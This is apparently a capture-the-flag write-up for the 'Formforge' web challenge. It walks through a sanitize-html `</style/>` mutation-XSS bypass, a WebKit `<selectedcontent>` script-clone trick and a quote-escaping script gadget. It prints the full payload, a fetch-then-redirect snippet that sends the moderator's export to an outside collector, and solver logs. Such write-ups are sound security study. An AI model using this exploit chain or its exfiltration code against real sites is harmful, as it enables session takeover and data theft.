# Formforge - BackdoorCTF 2026

| Player | Team | Division | Category |
|---|---|---|---|
| zham | 0xZen | Open | Web |

**Flag:** `flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}`

---

## 1. What we got

> Design a form, preview it, submit for moderation. The moderator reviews
> submissions in a browser. Your goal: run code in the moderator's session
> (strict CSP) and read `/moderator/export`.

Web, 410 points, 215 solves, author `burn`. Target: `http://136.71.2.216:6011/`.

`public.zip` contains the Express app and the moderator bot. The relevant files are `app/server.js`, `app/lib/sanitize.js`, `app/static/js/preview.js`, `bot/bot.js` and `package.json`. The app pins `sanitize-html` 2.17.5 and Playwright 1.65.1.

![recon](assets/01-recon.png)

---

## 2. The app and its defenses

`POST /api/forms` sanitizes `markup` and stores it under a random 12-hex id. `GET /forms/:id` then returns a preview page:

- the sanitized markup is embedded as JSON inside `<script type="application/json" id="form-data">`, with every `<` escaped as `\u003c`;
- the page loads `preview.js`, `widget.js?label=Preview` and `telemetry.js?page=/forms/<id>`;
- the response carries a strict CSP:

```text
default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self';
style-src 'self'; base-uri 'none'; frame-src 'none'; child-src 'none'
```

`GET /moderator/export` returns the flag only when the request has the `ff_mod` cookie equal to `MOD_TOKEN`. The bot polls `/api/queue` every 3 seconds, adds that cookie for the target origin, opens the reported form in Playwright WebKit, waits 1.5 seconds and closes the browser. The container is `mcr.microsoft.com/playwright:v1.65.1-jammy`, and the callback user-agent is Safari 27.2.

The sanitizer allowlist is:

```js
const OPTS = {
  allowedTags: ['b','i','em','strong','a','p','br','h1','h2','h3','label','input','form','ul','ol','li','style'],
  allowedAttributes: {},
  allowVulnerableTags: true,
};
```

`style` is allowed and `allowVulnerableTags` is true. `preview.js` is the obstacle:

```js
var tpl = document.createElement('template');
tpl.innerHTML = JSON.parse(raw.textContent);
var strip = tpl.content.querySelectorAll('svg > script');
for (var k = 0; k < strip.length; k++) strip[k].remove();
el.innerHTML = tpl.innerHTML;
sweep(el);
try { new MutationObserver(function(){ sweep(el); }).observe(el, { childList: true, subtree: true }); } catch (_) {}
```

`sweep` removes `iframe,frame,object,embed,frameset,portal` synchronously and recurses into shadow roots. The MutationObserver re-runs it on later child-list changes. So inline event handlers are blocked by CSP, fragment-inserted scripts are inert, direct `svg > script` children are stripped, and iframe or object payloads are removed before they load.

There is one useful same-origin script endpoint in `server.js`:

```js
app.get('/static/js/telemetry.js', (req, res) => {
  const page = String(req.query.page || '').replace(/"/g, '\\"');
  ...
  var __page="${page}";
```

Only `"` is escaped. If the raw query starts with `\";`, the server emits `\\";` and the quote closes the JS string. That gives us arbitrary same-origin JavaScript, but it has to be loaded under `script-src 'self'`. `widget.js` uses `JSON.stringify`, so it is safe and not useful.

![preview, CSP and bot](assets/02-preview.png)

---

## 3. The sanitizer bypass: `</style/>`

In sanitize-html 2.17.5, the `ontext` handler does `result += text` for an allowed `<style>` element. htmlparser2 treats `<style>` as raw text; its tokenizer only accepts `</style` when the next byte is `>` or whitespace, so `</style/>` does not close the raw-text state. The HTML5 parser also accepts a solidus on an end tag: `</style/>` closes the `<style>` element.

Put the markup after `</style/>`, then close the original style tag at the end:

```html
<style>x</style/>
  ...arbitrary markup and attributes...
</style>
```

sanitize-html sees one `<style>` element whose text contains everything else, so it returns the input unchanged. The browser closes `<style>` at `</style/>` and parses the rest as live DOM. The allowlist and `allowedAttributes: {}` do not apply to that text because htmlparser2 never parses it as tags.

This is the raw-text and solidus parser split that sanitize-html 2.17.6 fixed for disallowed `textarea`/`xmp` content (GHSA-jxwj-j7wr-gfrw, the `</textarea/>` mis-close). In this challenge `style` is explicitly allowed, so its text is passed through unescaped.

![mXSS parser split](assets/03-mxss.png)

---

## 4. Getting script execution in WebKit

With arbitrary markup, an `iframe srcdoc` would be the obvious path, and `frame-src 'none'` does not block `srcdoc`. But `sweep(el)` removes the iframe in the same task as `el.innerHTML`, before the iframe can load. Inline handlers and inline SVG scripts are blocked by CSP. We need a same-origin external script that survives both the strip and the sweep.

The direct script paths are dead:

- an HTML `<script src=...>` created by the fragment parser is already started and inert;
- an SVG `<script href=...>` created by the parser has `parserInserted = true`; `ScriptElement::ignoresLoadRequest()` and the parser path keep it inert, and changing the attribute does not revive it;
- inline SVG scripts and SMIL handlers are blocked by CSP;
- direct `svg > script` children are removed by `strip` anyway.

WebKit's `<selectedcontent>` element supplies the missing clone. When `<select><button><selectedcontent>` connects during the second parse, `HTMLSelectedContentElement::postConnectionSteps()` reaches `HTMLSelectElement::updateSelectedContent()`, then `HTMLOptionElement::cloneIntoSelectedContent()`. In WebKit r2388, the build pinned by Playwright 1.65.1, that function does no filtering at all:

```cpp
void HTMLOptionElement::cloneIntoSelectedContent(HTMLSelectedContentElement& selectedContent)
{
    ...
    NodeVector newChildren;
    for (RefPtr child = firstChild(); child; child = child->nextSibling())
        newChildren.append(child->cloneNode(CloneSubtree::Yes));
    selectedContent.replaceChildrenWithoutValidityCheck(WTF::move(newChildren));
}
```

Every direct child of the `<option>` is deep-cloned, scripts and frames included. WebKit added a filter for script and frame elements on November 7, 2026, after r2388 shipped.

A cloned SVG script gets a fresh non-parser-inserted element:

```cpp
Ref<Element> SVGScriptElement::cloneElementWithoutAttributesAndChildren(Document& document, CustomElementRegistry*) const
{
    return SVGScriptElement::create(tagQName(), document, false, alreadyStarted());
}
```

The `false` sets `parserInserted = false`; the parser-created SVG script in the option still has `alreadyStarted() == false`. When the clone connects under `<selectedcontent>`, `ScriptElement::postConnectionSteps()` sees `m_parserInserted == ParserInserted::No` and calls `prepareScript()`, which loads the `href`. `script-src 'self'` allows that same-origin load. The original script in `<option>` stays inert because it is parser-inserted.

A direct `svg > script` would have worked too, but `preview.js`'s `strip` pass removes direct `svg > script` children before the second parse. Nesting the script under `g` keeps it out of `querySelectorAll('svg > script')`. Because `<selectedcontent>` builds the clone through the DOM clone path instead of re-parsing the option's markup, the cloned `svg > g > script` element is connected as a new element and executes.

![selectedcontent clone path](assets/05-clone-path.png)

The local DOM test in WebKit shows both the original option script and the clone, and confirms the script ran (`scHTML` and `selHTML` both contain the cloned `svg > g > script`, and `scriptExecuted` is 1):

![DOM proof](assets/04-dom.png)

---

## 5. From script execution to the flag

The script has to be same-origin because of `script-src 'self'`. The `telemetry.js?page=` endpoint is the gadget:

```js
const page = String(req.query.page || '').replace(/"/g, '\\"');
...
var __page="${page}";
```

With `page` equal to `\";<js>//`, the query value becomes `\\";<js>//` after the quote replacement, and the browser parses:

```js
var __page="\\";<js>//";
```

The `\\` is one literal backslash, the next `"` closes the string, and `<js>` runs. Our JavaScript is:

```js
fetch('/moderator/export')
  .then(r => r.text())
  .then(f => { location = 'https://collector/?f=' + encodeURIComponent(f); });
```

`connect-src 'self'` allows the same-origin `fetch` and the browser attaches the moderator's `ff_mod` cookie, so `/moderator/export` returns the flag. Sending the flag to an external origin with `fetch` would be blocked by `connect-src`, but a top-level `location` navigation is not a fetch, and this CSP has no `navigate-to` directive. The bot follows that navigation and the collector receives `?f=flag{...}` inside the 1.5 second window.

The final payload used by the solver, with the long `page` value truncated, is:

```html
<style>x</style/>
<select><button><selectedcontent></selectedcontent></button>
<option>  svg > g > script href="/static/js/telemetry.js?page=%5C%22%3B...%3B%2F%2F"  </option>
</select></style>
```

![exploit flow](assets/06-exploit-flow.png)

---

## 6. Solve run

These are real WebKit screenshots of the local lab copy of the app. The page markup and CSS are the same as the live target. The form id and placeholder callback are from this local run.

![steps on the Compose page](assets/09-site-compose.png)

*Steps 1 to 3 on the Compose page: paste the payload into Markup, click Create preview, then click Send to moderator.*

![steps on the preview page](assets/10-site-preview.png)

*Steps 4 to 6 on the preview page: the moderator bot opens this URL, the cloned SVG script runs our same-origin telemetry gadget, and the page redirects to the collector with the flag.*

The payload was also checked end to end against the local lab running the same app, sanitize-html 2.17.5, Playwright 1.65.1 and WebKit r2388. In this run the `commit` wait resolved at 88 ms; the callback arrived at 1167 ms, before the 1500 ms review wait ended at 1591 ms:

```console
┌──(zham㉿kali)-[~/BackdoorCTF-2026/formforge]
└─$ node t64.js
payloadLength 349
commitMs 88 closedAt 1591
hits [
 {
  "url": "/?f=flag%7Blocal_test_placeholder%7D",
  "ms": 1167
 }
]
```

![local run](assets/07-local.png)

Then against the live target:

```console
┌──(zham㉿kali)-[~/BackdoorCTF-2026/formforge]
└─$ python3 solve.py --webhook-token <webhook-token>
[*] webhook baseline: 2 existing request(s)
[*] target         : http://136.71.2.216:6011
[*] callback       : https://webhook.site/<webhook-token>
[*] payload length : 410 bytes
[*] POST /api/forms -> 200, id=5bd7fc00b1bc
[*] POST /forms/5bd7fc00b1bc/report -> 200 {"ok":true}
[*] waiting up to 45s for the moderator bot...
[+] callback hit from 136.71.2.216 (United States of America)
[+] user-agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/27.2 Safari/605.1.15
[+] method GET https://webhook.site/<webhook-token>?f=flag%7Bf0rmf0rge_s3l3ct3dc0nt3nt_mXSS%7D
[+] raw callback f: flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}
FLAG: flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}
```

![live solve](assets/08-solve.png)

---

## 7. Flag

```
flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}
```

Solver: `solve.py` (attached). It builds the payload, creates the form, reports it, and can poll a webhook.site token or listen on a local port for the lab. Working notes are in `notes.md`.

---

## 8. Notes / what I learned

- `style` is allowed by the app, and sanitize-html 2.17.5 passes raw style text through unescaped. htmlparser2 only closes `<style>` on `</style>`, while the browser closes it on `</style/>`. That parser split gives arbitrary markup and attributes.
- `preview.js` only removed direct `svg > script` children and swept framing elements synchronously. The nested `svg > g > script` survived, and WebKit r2388's `<selectedcontent>` clone copied every option child without filtering, creating a fresh SVG script without `parserInserted = true`. WebKit added a script/frame filter shortly after this build.
- The strict CSP still allows same-origin scripts. `telemetry.js?page=` turned a quote-escaping bug into arbitrary JS, and a same-origin `fetch` plus top-level navigation turned that into the flag and exfiltration.
- Browser-internal clone operations are worth checking for script elements. Cloning an SVG script is not the same as a parser-created script, and the `<selectedcontent>` clone runs synchronously while `innerHTML` is being parsed.
